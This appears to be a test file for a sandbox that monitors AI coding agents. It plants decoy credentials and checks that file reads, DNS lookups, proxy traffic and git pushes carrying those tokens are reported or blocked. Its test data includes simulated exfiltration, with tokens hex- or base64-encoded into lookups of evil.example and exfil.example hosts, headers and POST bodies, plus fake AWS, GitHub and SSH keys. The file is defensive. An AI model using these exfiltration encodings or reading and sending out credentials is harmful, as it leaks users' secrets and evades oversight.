"""Canary files: planting (never over a file, private modes, out of Git), what the supervisor sees (inotify, DNS),
what the proxy sees (URL, headers, body, encodings, TLS names), the push check, the launcher's actions and the
choices (options, project, defaults, policy, rulesets)."""
import argparse
import base64
import gzip
import importlib.util
import json
import os
from pathlib import Path
import re
import shutil
import signal
import socket
import ssl
import stat
import struct
import subprocess
import threading
import time
from unittest.mock import Mock
import urllib.parse

import pytest

ROOT = Path(__file__).resolve().parents[1]


def load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


c = load("sandbox_canary_test", ROOT / "sandbox/canary.py")
rt = load("sandbox_runtime_canary_test", ROOT / "sandbox/runtime.py")
privacy = load("sandbox_privacy_canary_test", ROOT / "sandbox/privacy.py")
s = load("agent_sandbox_canary_test", ROOT / "sandbox/agent_sandbox.py")
proxy_tests = load("proxy_tests_for_canaries", ROOT / "tests/test_proxy.py")
pki = proxy_tests.pki  # the fixture: a session CA and an upstream CA with a certificate for example.test


def namespace(tmp_path, **changes):
    work = tmp_path / "work"
    work.mkdir(exist_ok=True)
    home = tmp_path / "home"
    home.mkdir(mode=0o700, exist_ok=True)
    values = {"run_id": "codex-canary1", "agent": "codex", "backend": "podman", "state_dir": None,
              "workspaces": [str(work)], "workspace_ro": False, "mount": [], "kit_mounts": [],
              "canary_categories": ("credentials", "home", "workspace"), "rulesets": [], "frontier": False,
              "llm": None, "tmux_socket_dir": None, "pod_name": None}
    values.update(changes)
    return argparse.Namespace(**values), home, work


def git(*args, cwd):
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True,
                          env={**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
                               "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_GLOBAL": "/dev/null"}).stdout


# --- tokens ---------------------------------------------------------------------------------------

def test_tokens_have_real_shapes_but_are_worthless():
    key, secret = c.aws_key_id(), c.aws_secret()
    assert re.fullmatch(r"AKIA[A-Z0-9]{9}EXAMPLE", key) and len(secret) == 40 and secret.endswith("EXAMPLEKEY")
    token = c.github_token()
    assert re.fullmatch(r"ghp_[A-Za-z0-9]{36}", token)
    body, checksum = token[4:34], token[34:]
    crc = __import__("zlib").crc32(body.encode())
    for alphabet in (c.DIGITS + c.UPPER + c.LOWER, c.DIGITS + c.LOWER + c.UPPER):
        assert checksum != c.base62(crc, alphabet)  # GitHub rejects it without a lookup
    # Secret scanners take them for credentials: the privacy check's own patterns match.
    shapes = {p.id: p.regex for p in privacy.builtin_rules().patterns}
    assert shapes["aws-access-key-id"].search(key) and shapes["github-token"].search(token)
    text, key_token = c.ssh_private_key()
    assert shapes["private-key"].search(text) and key_token in text.splitlines()[2]
    for spec in c.credential_files() + c.home_files() + [c.workspace_file(0)]:
        assert all(value in spec["content"] for value in spec["tokens"].values()), spec["id"]
        hosts = re.findall(r"(?:https?://|@|machine |^)([a-z0-9.-]+\.[a-z]+)(?::\d+)?(?:[/\s]|$)", spec["content"], re.M)
        assert all(host.endswith(".internal") or host.endswith("googleusercontent.com") for host in hosts), hosts


def test_the_gh_decoy_names_github_com_first_without_a_login():
    """Regression (3b360592f, 2026-11-11): gh takes the first host of hosts.yml as its default. The decoy named its
    internal host first, so a sandbox given a real GH_TOKEN (for github.com) sent its gh calls to the decoy's host.
    github.com comes first, with no login of its own; the decoy's login lies under its own host."""
    for _ in range(3):
        spec = next(spec for spec in c.credential_files() if spec["id"] == "gh")
        hosts = re.findall(r"^([^\s:#][^:\n]*):\s*$", spec["content"], re.M)
        assert hosts[0] == "github.com" and len(hosts) == 2 and hosts[1].endswith(".internal"), hosts
        first_block = spec["content"].split(f"{hosts[1]}:")[0]
        assert "oauth_token" not in first_block and "users" not in first_block, first_block
        assert all(value in spec["content"].split(f"{hosts[1]}:")[1] for value in spec["tokens"].values())


def test_each_canary_has_its_own_tokens():
    first, second = c.credential_files(), c.credential_files()
    assert {v for spec in first for v in spec["tokens"].values()}.isdisjoint(
        {v for spec in second for v in spec["tokens"].values()})


@pytest.mark.parametrize("prefix", range(6))
def test_forms_find_a_token_however_it_is_encoded(prefix):
    token = c.aws_secret()  # has / and + in it, often
    matcher = rt.CanaryMatcher([[text, "aws", encoding] for text, encoding in c.forms(token).items()])
    pad, tail = os.urandom(prefix), os.urandom(3)
    payload = pad + token.encode() + tail
    carried = {
        "plain": b"x=" + token.encode(),
        "url": urllib.parse.quote(token, safe="").encode(),
        "url-lower": re.sub(r"%[0-9A-F]{2}", lambda m: m.group().lower(), urllib.parse.quote(token, safe="")).encode(),
        "query": urllib.parse.urlencode({"k": token}).encode(),
        "json": json.dumps({"k": token}).encode(),
        "json-slash": json.dumps({"k": token}).replace("/", "\\/").encode(),
        "base64": base64.b64encode(payload),
        "base64url": base64.urlsafe_b64encode(payload),
        "basic": b"Authorization: Basic " + base64.b64encode(b"user:" + token.encode()),
        "hex": payload.hex().encode(),
    }
    for label, data in carried.items():
        assert matcher.find(data) is not None, label
    assert matcher.find(base64.b64encode(os.urandom(64))) is None


@pytest.mark.parametrize("prefix", range(5))
def test_name_forms_find_a_token_in_a_host_name(prefix):
    token = c.github_token()
    matcher = rt.CanaryMatcher([[text, "gh", e] for text, e in c.name_forms(token).items()], lower=True)
    data = b"x" * prefix + token.encode()
    b32 = base64.b32encode(data).decode().rstrip("=").lower()
    for name in (f"{token.lower()}.evil.example", f"{data.hex()[:40]}.{data.hex()[40:]}.evil.example",
                 ".".join(b32[i:i + 50] for i in range(0, len(b32), 50)) + ".evil.example",
                 f"{token.upper()}.Evil.Example."):
        assert matcher.name(name), name
    assert not matcher.name("api.github.com")


# --- planting --------------------------------------------------------------------------------------

def test_planting_is_private_old_looking_and_never_over_a_file(tmp_path):
    a, home, work = namespace(tmp_path)
    (home / ".aws").mkdir()
    (home / ".aws/credentials").write_text("mine\n")
    plan = c.plant(a, home)
    ids = {e["id"] for e in plan.entries}
    assert "aws" not in ids and (home / ".aws/credentials").read_text() == "mine\n"
    assert {"gcloud", "ssh", "gh", "netrc", "git-credentials", "passwords", "kube", "env"} <= ids
    for entry in plan.entries:
        info = os.lstat(entry["host_path"])
        assert stat.S_IMODE(info.st_mode) == 0o600 and info.st_mtime < time.time() - 86400 * 19
        assert entry["sandbox_path"].startswith("/work/" if entry["root"] == "workspace" else "/root/")
    assert stat.S_IMODE(os.stat(home / ".ssh").st_mode) == 0o700
    # The record (with the tokens) is outside the HOME and the workspace, private.
    record = c.run_state(a.run_id)
    assert stat.S_IMODE(record.stat().st_mode) == 0o600 and stat.S_IMODE(record.parent.stat().st_mode) == 0o700
    assert str(home) not in str(record) and str(work) not in str(record)
    plan.finish()
    assert (home / ".aws/credentials").read_text() == "mine\n"
    assert not (home / ".ssh").exists() and not (home / ".config").exists() and not (work / ".env").exists()


def test_links_left_in_a_home_are_never_followed(tmp_path):
    a, home, _ = namespace(tmp_path, canary_categories=("credentials",))
    outside = tmp_path / "outside"
    outside.mkdir()
    (home / ".aws").symlink_to(outside)
    (home / ".config").symlink_to(outside)
    (home / ".netrc").symlink_to(outside / "netrc")
    plan = c.plant(a, home)
    assert list(outside.iterdir()) == []
    assert {e["id"] for e in plan.entries} == {"ssh", "git-credentials"}
    plan.finish()


def test_workspace_canary_stays_out_of_git_and_goes_at_the_end(tmp_path):
    a, home, work = namespace(tmp_path, canary_categories=("workspace",))
    git("init", "-q", cwd=work)
    (work / "app.py").write_text("print(1)\n")
    (work / ".git/info").mkdir(exist_ok=True)
    (work / ".git/info/exclude").write_text("*.log")  # no newline at the end
    plan = c.plant(a, home)
    assert [e["id"] for e in plan.entries] == ["env"] and (work / ".env").exists()
    assert ".env" not in git("status", "--porcelain", "--ignored=no", cwd=work)
    git("add", "-A", cwd=work)
    assert ".env" not in git("diff", "--cached", "--name-only", cwd=work)
    assert (work / ".git/info/exclude").read_text().startswith("*.log\n# sandbox-ai canary (codex-canary1)")
    plan.finish()
    assert not (work / ".env").exists() and (work / ".git/info/exclude").read_text() == "*.log\n"


def test_a_workspace_file_of_that_name_is_left_alone(tmp_path):
    a, home, work = namespace(tmp_path, canary_categories=("workspace",))
    (work / ".env").write_text("REAL=1\n")
    assert c.plant(a, home) is not None and (work / ".env").read_text() == "REAL=1\n"
    a, home, work = namespace(tmp_path, canary_categories=("workspace",), workspace_ro=True)
    (work / ".env").unlink()
    plan = c.plant(a, home)
    assert plan.entries == [] and any("--workspace-ro" in n for n in plan.notes)


def test_a_killed_run_is_tidied_up_by_the_next(tmp_path, monkeypatch):
    a, home, work = namespace(tmp_path, canary_categories=("workspace",))
    git("init", "-q", cwd=work)
    plan = c.plant(a, home)
    record = json.loads(c.run_state(a.run_id).read_text())
    record["pid"] = 2 ** 22 + 1  # a launcher that is gone
    c.write_json(c.run_state(a.run_id), record)
    assert (work / ".env").exists()
    notes = c.tidy()
    assert notes and not (work / ".env").exists() and "canary" not in (work / ".git/info/exclude").read_text()
    assert json.loads(c.run_state(a.run_id).read_text())["status"] == "abandoned"
    del plan


def test_a_kept_home_keeps_its_canaries(tmp_path):
    a, home, _ = namespace(tmp_path, canary_categories=("credentials",), state_dir=str(tmp_path / "home"))
    first = c.plant(a, home)
    tokens = {e["id"]: e["tokens"] for e in first.entries}
    first.finish()
    assert (home / ".aws/credentials").exists()  # kept with the HOME
    (home / ".netrc").unlink()  # gone: planted again, the same
    (home / ".git-credentials").write_text("changed by someone\n")  # changed: no canary any more, left alone
    second = c.plant(argparse.Namespace(**{**vars(a), "run_id": "codex-canary2"}), home)
    again = {e["id"]: e["tokens"] for e in second.entries}
    assert again["aws"] == tokens["aws"] and again["netrc"] == tokens["netrc"] and "git-credentials" not in again
    assert (home / ".git-credentials").read_text() == "changed by someone\n"
    assert any(".git-credentials changed" in n for n in second.notes)
    second.finish()
    # Off for this HOME: the unchanged ones go, the changed one stays.
    third = c.plant(argparse.Namespace(**{**vars(a), "run_id": "codex-canary3", "canary_categories": ()}), home)
    assert not (home / ".aws/credentials").exists() and (home / ".git-credentials").exists()
    third.finish()


def test_a_mount_on_top_hides_nothing(tmp_path):
    a, home, _ = namespace(tmp_path, canary_categories=("credentials",), mount=[f"{tmp_path}:/root/.ssh:ro"],
                           kit_mounts=[(tmp_path, "/root/.config/gh", "ro")])
    plan = c.plant(a, home)
    ids = {e["id"] for e in plan.entries}
    assert "ssh" not in ids and "gh" not in ids and "aws" in ids
    plan.finish()


# --- choices --------------------------------------------------------------------------------------

def test_categories_from_options_project_defaults_and_policy(tmp_path, monkeypatch):
    ws = str(tmp_path)
    parse = lambda *args: s.parse_args(["codex", "--no-config", "-w", ws, *args])
    assert c.categories(parse()) == ("credentials", "home")  # the default
    assert c.categories(parse("--canaries", "all")) == c.CATEGORIES
    assert c.categories(parse("-cn", "workspace,home")) == ("home", "workspace")
    assert c.categories(parse("--no-canaries")) == ()
    assert c.categories(parse("-nn")) == ()
    assert c.categories(parse("--probe")) == ()
    with pytest.raises(ValueError, match="categories are"):
        c.categories(parse("--canaries", "creds"))
    a = parse()
    a.canary_default = ["home"]
    assert c.categories(a) == ("home",)
    a = parse("--canaries", "workspace")
    a.canary_default = False
    assert c.categories(a) == ("workspace",)  # the option wins over the defaults file
    a = parse("--no-canaries")
    a.require_canaries = True
    with pytest.raises(ValueError, match="requires canary files"):
        c.categories(a)
    a = parse("--canaries", "home")
    a.require_canaries = ["workspace"]
    assert c.categories(a) == ("home", "workspace")
    a = parse()
    a.canary_default, a.require_canaries = False, True
    assert c.categories(a) == ("credentials", "home")
    assert c.check_policy_value(True) and c.check_policy_value(["home"]) and not c.check_policy_value(["x"])
    assert not c.check_policy_value("yes")


def test_project_key_and_defaults_file(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    work = tmp_path / "w"
    work.mkdir()
    config = work / s.CONFIG_NAME
    config.write_text(json.dumps({"version": 1, "agent": "codex", "canaries": ["workspace", "credentials"]}))
    s.trust_config(config)
    a = s.parse_args(["codex", "--workspace", str(work)])
    _, document = s.load_project_config(a)
    merged = s.parse_args(s.merge_config(["codex", "--workspace", str(work)], a, document))
    assert c.categories(merged) == ("credentials", "workspace")
    merged = s.parse_args(s.merge_config(["codex", "--workspace", str(work), "--no-canaries"], a, document))
    assert c.categories(merged) == ()  # the command line wins
    config.write_text(json.dumps({"version": 1, "agent": "codex", "canaries": "all"}))
    s.trust_config(config)
    with pytest.raises(ValueError, match="canaries is false or a list"):
        s.load_project_config(a)
    defaults = tmp_path / "config/sandbox-ai/defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    defaults.write_text(json.dumps({"version": 1, "canaries": False}))
    assert s.load_user_defaults(a) == {"version": 1, "canaries": False}
    defaults.write_text(json.dumps({"version": 1, "canaries": ["nope"]}))
    with pytest.raises(ValueError, match="categories are"):
        s.load_user_defaults(a)


def test_policy_require_canaries_and_forbid(tmp_path, monkeypatch):
    policy = {"version": 1, "require_canaries": ["workspace"], "forbid": ["--no-canaries"]}
    a = s.parse_args(["codex", "--no-config", "-w", str(tmp_path), "--no-canaries"])
    with pytest.raises(ValueError, match="--no-canaries is not allowed"):
        s.check_policy(a, policy)
    a = s.parse_args(["codex", "--no-config", "-w", str(tmp_path)])
    s.check_policy(a, policy)
    assert c.categories(a) == ("credentials", "home", "workspace")
    contracts = load("contracts_for_canaries", ROOT / "tests/test_agent_sandbox_contracts.py")
    path = contracts.policy_file(tmp_path, {"version": 1, "require_canaries": "yes"}, monkeypatch)
    with pytest.raises(ValueError, match="require_canaries is true, false or a list"):
        s.load_policy(path)
    path = contracts.policy_file(tmp_path, {"version": 1, "require_canaries": ["home"]}, monkeypatch)
    assert s.load_policy(path)["require_canaries"] == ["home"]


def test_rulesets_decide_the_strictest():
    assert c.decisions([]) == {"on_read": "report", "on_send": "stop", "by": {}}
    rules = [{"name": "policy", "canary": {"on_send": "block"}}, {"name": "rules.json", "canary": {"on_read": "pause"}},
             {"name": "project", "canary": {"on_read": "ask", "on_send": "report"}}]
    assert c.decisions(rules) == {"on_read": "pause", "on_send": "block",
                                  "by": {"on_read": "rules.json", "on_send": "policy"}}
    assert rt.Ruleset.validated({"version": 1, "canary": {"on_read": "stop"}}, "x")["canary"] == {"on_read": "stop"}
    assert "canary" not in rt.Ruleset.validated({"version": 1}, "x")
    for bad in ({"on_read": "block"}, {"on_send": "ask"}, {"when": "x"}, {}, "stop"):
        with pytest.raises(rt.RuleError, match='"canary" takes'):
            rt.Ruleset.validated({"version": 1, "canary": bad}, "x")
    # A ruleset with only a canary section passes the launcher's checks, and the proxy is not bothered with it.
    a = s.parse_args(["codex", "--no-config", "-w", "/nonexistent-ws", "--no-proxy"])  # no ruleset of its own
    a.policy_rules, a.project_document = {"version": 1, "canary": {"on_read": "ask"}}, None
    assert c.decisions(s.load_rulesets(a))["on_read"] == "ask"
    assert s.proxy_rules(a, {}) == {"rules": [], "pinned": {}}  # no HTTP rules (the addresses always go along)


# --- the supervisor: files and names --------------------------------------------------------------

def events(directory, until=None, wait=3.0):
    path = Path(directory) / rt.CANARY_EVENTS
    deadline = time.monotonic() + wait
    while True:
        found = [json.loads(line) for line in path.read_text().splitlines()] if path.exists() else []
        if (until is None and found) or (until is not None and until(found)) or time.monotonic() > deadline:
            return found
        time.sleep(0.05)


def test_the_supervisor_sees_reads_changes_renames_and_deletes(tmp_path):
    root = tmp_path / "root"
    (root / ".aws").mkdir(parents=True)
    canary, other = root / ".aws/credentials", root / ".aws/config"
    canary.write_text("[x]\n")
    other.write_text("[y]\n")
    control = tmp_path / "control"
    control.mkdir()
    (control / rt.CANARY_CONFIG).write_text(json.dumps({"files": [{"id": "aws", "path": str(canary), "reads": "alert"}],
                                                        "names": []}))
    watcher = rt.Canaries.load(control).start()
    try:
        time.sleep(0.2)
        os.stat(canary)  # a stat is no read
        other.read_text()  # nor is a file next to it
        assert events(control, wait=0.5) == []
        canary.read_text()
        canary.read_text()  # once within a few seconds
        found = events(control, until=lambda f: any(e["event"] == "read" for e in f))
        assert [(e["event"], e["canary"], e["path"]) for e in found] == [("read", "aws", str(canary))]
        os.rename(canary, root / ".aws/old")
        (root / ".aws/old").unlink()
        found = events(control, until=lambda f: {"move", "delete"} <= {e["event"] for e in f})
        assert {"move", "delete"} <= {e["event"] for e in found}
    finally:
        watcher.close()
    assert not watcher.thread.is_alive()


def test_the_supervisor_reports_a_file_it_cannot_watch(tmp_path):
    (tmp_path / rt.CANARY_CONFIG).write_text(json.dumps({"files": [{"id": "x", "path": str(tmp_path / "missing")}]}))
    watcher = rt.Canaries.load(tmp_path).start()
    try:
        found = events(tmp_path)
        assert found[0]["event"] == "error" and found[0]["canary"] == "x"
    finally:
        watcher.close()
    assert rt.Canaries.load(tmp_path / "none") is None


def test_dns_stub_reports_a_token_in_a_lookup(tmp_path, monkeypatch):
    token = c.github_token()
    control = tmp_path / "control"
    control.mkdir()
    (control / rt.CANARY_CONFIG).write_text(json.dumps({"files": [], "names": [
        [text, "gh", e] for text, e in c.name_forms(token).items()]}))
    canaries = rt.Canaries.load(control)
    monkeypatch.setattr(rt, "LOG_DIR", tmp_path)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    stop = threading.Event()
    thread = threading.Thread(target=rt.dns_logger, args=(set(), port, stop, None, (), None, canaries), daemon=True)
    thread.start()
    time.sleep(0.2)
    name = token.encode().hex()[:60] + "." + token.encode().hex()[60:] + ".exfil.example"

    def query(host):
        question = b"".join(bytes([len(p)]) + p.encode() for p in host.split(".")) + b"\0\0\1\0\1"
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
            client.settimeout(2)
            client.sendto(struct.pack("!HHHHHH", 7, 0x100, 1, 0, 0, 0) + question, ("127.0.0.1", port))
            return client.recv(512)
    try:
        assert query("pypi.org")[3] & 0xF == 3  # NXDOMAIN, nothing found
        assert query(name)[3] & 0xF == 3
        found = events(control)
        assert [(e["event"], e["source"], e["canary"], e["encoding"]) for e in found] == [("send", "dns", "gh", "hex")]
    finally:
        stop.set()
        thread.join(3)



@pytest.mark.parametrize("decided", [None, "canaries"])
def test_dns_stub_forwards_a_token_the_runs_canaries_report_lets_pass_and_reports_it(tmp_path, monkeypatch, decided):
    """canaries=report (the pentest presets, user 2026-12-18: report only, without exception): a lookup with a token is
    reported with the setting that decided, and goes on as any lookup does (forwarded where DNS is allowed); without it the
    token stays in the sandbox, as before."""
    token = c.github_token()
    control = tmp_path / "control"
    control.mkdir()
    (control / rt.CANARY_CONFIG).write_text(json.dumps({"files": [], "names": [
        [text, "gh", e] for text, e in c.name_forms(token).items()]}))
    canaries = rt.Canaries.load(control)
    canaries.reported = lambda name: decided
    monkeypatch.setattr(rt, "LOG_DIR", tmp_path)
    upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    upstream.bind(("127.0.0.1", 0))
    upstream.settimeout(0.2)
    asked, stop = [], threading.Event()

    def nameserver():
        while not stop.is_set():
            try:
                query, peer = upstream.recvfrom(512)
            except OSError:
                continue
            asked.append(query)
            upstream.sendto(query[:2] + b"\x81\x83" + query[4:], peer)  # NXDOMAIN, as a real server says
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    threads = [threading.Thread(target=nameserver, daemon=True),
               threading.Thread(target=rt.dns_logger, args=(set(), port, stop, None, (), None, canaries,
                                                            lambda: ["127.0.0.1"], upstream.getsockname()[1]),
                                daemon=True)]
    for thread in threads:
        thread.start()
    time.sleep(0.2)
    name = token.encode().hex()[:60] + "." + token.encode().hex()[60:] + ".exfil.example"
    question = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0\0\1\0\1"
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
            client.settimeout(3)
            client.sendto(struct.pack("!HHHHHH", 7, 0x100, 1, 0, 0, 0) + question, ("127.0.0.1", port))
            assert client.recv(512)[3] & 0xF == 3
        found = events(control)
        assert [(e["event"], e["source"], e["canary"], e.get("decided")) for e in found] == [("send", "dns", "gh", decided)]
        assert len(asked) == (1 if decided else 0)
    finally:
        stop.set()
        for thread in threads:
            thread.join(3)
        upstream.close()


def test_the_runs_decisions_say_whether_a_canary_token_is_reported_only():
    """RunDecisions.canaries_reported(HOST, HELD): the setting that lets a token to HOST pass, reported (canaries=report,
    the run's or its pentest profile's), else None - never where a ruleset, the mode or the policy holds it (HELD)."""
    assert rt.RunDecisions({"canaries": "report"}, None, None).canaries_reported("x.example") == "canaries"
    assert rt.RunDecisions({"canaries": "report"}, None, None).canaries_reported("x.example", held=True) is None
    assert rt.RunDecisions({"canaries": "block"}, None, None).canaries_reported("x.example") is None
    assert rt.RunDecisions({}, None, None).canaries_reported("x.example") is None
    assert rt.RunDecisions({"canaries@lab.example": "report"}, None, None).canaries_reported("a.lab.example") == \
        "canaries@lab.example"
    profile = {"format": rt.PROFILE_FORMAT, "version": rt.PROFILE_VERSION, "name": "P", "decide": {"canaries": "report"}}
    assert rt.RunDecisions({}, None, None, profile=profile).canaries_reported("x.example") == "profile:P"
    scoped = {**profile, "scope": ["lab.example"]}
    assert rt.RunDecisions({}, None, None, profile=scoped).canaries_reported("other.example") is None


def test_the_runs_rules_say_whether_a_ruleset_the_mode_or_the_policy_holds_the_canary_decision():
    """RunRules.canary_held(): proxy.json "canary" "on_send_by" with a block at the start, then what `sandbox-ai mode`
    set (settings "canary_block")."""
    assert rt.RunRules({"canary": {"block": True, "on_send_by": "ruleset r"}}).canary_held() is True
    assert rt.RunRules({"canary": {"block": True}}).canary_held() is False
    assert rt.RunRules({"canary": {"block": False, "on_send_by": "mode"}}).canary_held() is False
    assert rt.RunRules({}).canary_held() is False
    rules = rt.RunRules({"canary": {"block": True}})
    rules.settings = {"canary_block": True}
    assert rules.canary_held() is True
    rules.settings = {"canary_block": False}
    assert rules.canary_held() is False

# --- the proxy ------------------------------------------------------------------------------------

class Who:
    """Stands in for the supervisor's channel: records what the proxy reports."""

    def __init__(self):
        self.requests = []

    def request(self, kind, details):
        if kind != "who":
            self.requests.append((kind, details))
        pending = proxy_tests.rt.Pending(argparse.Namespace(waiting={}), 1)  # the proxy's own module
        pending.answer = {"process": {"comm": "curl"}}
        pending.event.set()
        return pending


def canary_proxy(tmp_path, pki, tokens, block=True, models=()):
    upstream = proxy_tests.serve(proxy_tests.Handler, pki["server"])
    request, names = {}, {}
    for ident, token in tokens:
        for text, encoding in c.forms(token).items():
            request[text] = [text, ident, encoding]
        for text, encoding in c.name_forms(token).items():
            names[text] = [text, ident, encoding]
    proxy = proxy_tests.Proxy(tmp_path, pki, upstream.server_address[1], {"canary": {
        "forms": list(request.values()), "names": list(names.values()), "block": block, "model_hosts": list(models)}})
    proxy.server.who = Who()
    return proxy, upstream


def send(proxy, pki, request, name="example.test"):
    try:
        return proxy_tests.https_request(proxy.port, pki["ca"], request, name)
    except (ssl.SSLError, OSError):
        return b""


TOKEN_CASES = {
    "url": lambda t: f"GET /x?key={t} HTTP/1.1\r\nHost: example.test\r\nConnection: close\r\n\r\n".encode(),
    "url-encoded": lambda t: f"GET /x?{urllib.parse.urlencode({'key': t})} HTTP/1.1\r\nHost: example.test\r\n"
                             "Connection: close\r\n\r\n".encode(),
    "header": lambda t: f"GET / HTTP/1.1\r\nHost: example.test\r\nX-Data: {t}\r\nConnection: close\r\n\r\n".encode(),
    "basic-auth": lambda t: ("GET / HTTP/1.1\r\nHost: example.test\r\nAuthorization: Basic " +
                             base64.b64encode(f"ci:{t}".encode()).decode() + "\r\nConnection: close\r\n\r\n").encode(),
    "body": lambda t: body_request(json.dumps({"stolen": t}).encode()),
    "body-base64": lambda t: body_request(base64.b64encode(b"\x00\x01" + t.encode() + b"\n" * 2000)),
    "body-chunked-split": lambda t: (b"POST /up HTTP/1.1\r\nHost: example.test\r\nTransfer-Encoding: chunked\r\n"
                                     b"Connection: close\r\n\r\n" + chunk(b"a" * 100 + t.encode()[:9])
                                     + chunk(t.encode()[9:] + b"z" * 50) + b"0\r\n\r\n"),
    "body-gzip": lambda t: body_request(gzip.compress(b"head " + t.encode() + b" tail"), "Content-Encoding: gzip\r\n"),
}


def chunk(data):
    return f"{len(data):x}\r\n".encode() + data + b"\r\n"


def body_request(body, extra=""):
    return (f"POST /up HTTP/1.1\r\nHost: example.test\r\nContent-Length: {len(body)}\r\n{extra}"
            "Connection: close\r\n\r\n").encode() + body


@pytest.mark.parametrize("case", sorted(TOKEN_CASES))
def test_a_token_leaving_is_refused_and_reported(tmp_path, pki, case):
    token = c.aws_secret()
    proxy, upstream = canary_proxy(tmp_path, pki, [("aws", token)])
    try:
        answer = send(proxy, pki, TOKEN_CASES[case](token))
        assert answer.startswith(b"HTTP/1.1 403") and b"must not leave the sandbox" in answer
        record = proxy.records(until=lambda r: r.get("event") == "denied")[-1]
        assert record["event"] == "denied" and record["canary"]["canary"] == "aws"
        where = record["canary"]["where"]
        assert where == {"url": "url", "url-encoded": "url", "header": "header", "basic-auth": "header"}.get(case, "body")
        kind, details = proxy.server.who.requests[0]
        assert kind == "canary" and details["event"] == "send" and details["canary"] == "aws"
        assert details["process"] == {"comm": "curl"}
        if case == "body-gzip":
            assert details["encoding"].endswith("+gzip")
    finally:
        proxy.close()
        upstream.shutdown()


def test_report_only_lets_it_pass_and_notes_it(tmp_path, pki):
    token = c.github_token()
    proxy, upstream = canary_proxy(tmp_path, pki, [("gh", token)], block=False)
    try:
        answer = send(proxy, pki, body_request(f"token={token}".encode()))
        assert answer.startswith(b"HTTP/1.1 201") and token.encode() in answer
        record = proxy.records(until=lambda r: r.get("event") == "http")[-1]
        assert record["canary"] == {"canary": "gh", "encoding": "plain", "where": "body"}
        assert proxy.server.who.requests[0][1]["event"] == "send"
    finally:
        proxy.close()
        upstream.shutdown()


def test_a_token_in_a_model_request_entered_the_conversation(tmp_path, pki):
    """The agent read a canary and its model request carries it: reported (once) as context, never blocked."""
    token = c.aws_key_id()
    proxy, upstream = canary_proxy(tmp_path, pki, [("aws", token)], models=["example.test"])
    try:
        for _ in range(2):
            answer = send(proxy, pki, body_request(json.dumps({"messages": [{"content": token}]}).encode()))
            assert answer.startswith(b"HTTP/1.1 201")
        sent = [d for k, d in proxy.server.who.requests if k == "canary"]
        assert [d["event"] for d in sent] == ["context"]
    finally:
        proxy.close()
        upstream.shutdown()


def test_a_token_in_the_tls_name_is_refused(tmp_path, pki):
    token = c.github_token()
    proxy, upstream = canary_proxy(tmp_path, pki, [("gh", token)])
    try:
        hexed = token.encode().hex()
        assert send(proxy, pki, b"GET / HTTP/1.1\r\n\r\n", name=f"{hexed[:40]}.{hexed[40:]}.example.test") == b""
        record = proxy.records(until=lambda r: r.get("event") == "denied")[-1]
        assert record["canary"]["where"] == "sni" and record["canary"]["encoding"] == "hex"
    finally:
        proxy.close()
        upstream.shutdown()


def test_ordinary_traffic_passes_and_a_split_token_is_a_known_limit(tmp_path, pki):
    token = c.aws_secret()
    proxy, upstream = canary_proxy(tmp_path, pki, [("aws", token)])
    try:
        assert send(proxy, pki, body_request(b"hello " * 1000)).startswith(b"HTTP/1.1 201")
        # Half a token in each of two requests: neither carries the token (documented limit).
        assert send(proxy, pki, body_request(token[:20].encode())).startswith(b"HTTP/1.1 201")
        assert send(proxy, pki, body_request(token[20:].encode())).startswith(b"HTTP/1.1 201")
        assert proxy.server.who.requests == []
    finally:
        proxy.close()
        upstream.shutdown()


# --- the push check -------------------------------------------------------------------------------

def push_setup(tmp_path, content):
    work = tmp_path / "w"
    work.mkdir(parents=True)
    git("init", "-q", "-b", "main", cwd=work)
    (work / "notes.txt").write_text(content)
    git("add", "-A", cwd=work)
    git("commit", "-qm", "x", cwd=work)
    head = git("rev-parse", "HEAD", cwd=work).strip()
    return work, {"url": "https://git.corp.internal/team/app", "commands": [["0" * 40, head, "refs/heads/main"]],
                  "advertised": []}


@pytest.mark.parametrize("block", [True, False])
def test_the_push_check_finds_canary_tokens_for_any_remote(tmp_path, block):
    token = c.aws_key_id()
    work, request = push_setup(tmp_path, f"key = {token}\n")
    config = {"mode": "public", "own_hosts": [], "workspaces": [{"path": str(work), "rules": {"pattern": []}}],
              "canaries": [{"id": "aws", "tokens": [token]}], "canary_block": block}
    verdict = privacy.push_verdict(config, request)
    assert verdict["canary"] == ["aws"] and verdict["ok"] is (not block)
    assert token not in json.dumps(verdict)
    clean, request = push_setup(tmp_path / "clean", "nothing\n")
    config["workspaces"] = [{"path": str(clean), "rules": {"pattern": []}}]
    assert privacy.push_verdict(config, request) == {"ok": True, "message": "not a public remote"}
    assert privacy.push_verdict({**config, "canaries": []}, request) == {"ok": True, "message": "not a public remote"}


def test_the_proxy_reports_what_the_push_check_found():
    server = argparse.Namespace(who=Who(), asked_by=lambda record: {})
    entry = {"url": "https://x/y"}
    rt.canary_push(server, {"ok": False, "canary": ["aws"]}, entry, {})
    assert server.who.requests[0][1]["source"] == "push" and entry["canary"] == {"canary": "aws", "where": "push"}


# --- the launcher's side --------------------------------------------------------------------------

class Launcher:
    PROVIDERS, FRONTIER = s.PROVIDERS, s.FRONTIER

    def __init__(self):
        self.commands, self.signals = [], []

    def podman_command(self, a, *args):
        return ["podman", *args]

    def load_sessions_module(self):
        return argparse.Namespace(signal_tree=lambda pid, sig: self.signals.append((pid, sig)))

    def load_rulesets(self, a):
        return a.rulesets

    def workspace_targets(self, a):
        return [(a.workspaces[0], "/work")]

    @staticmethod
    def parse_mount(value):
        return s.parse_mount(value)


def armed(tmp_path, rulesets=(), **changes):
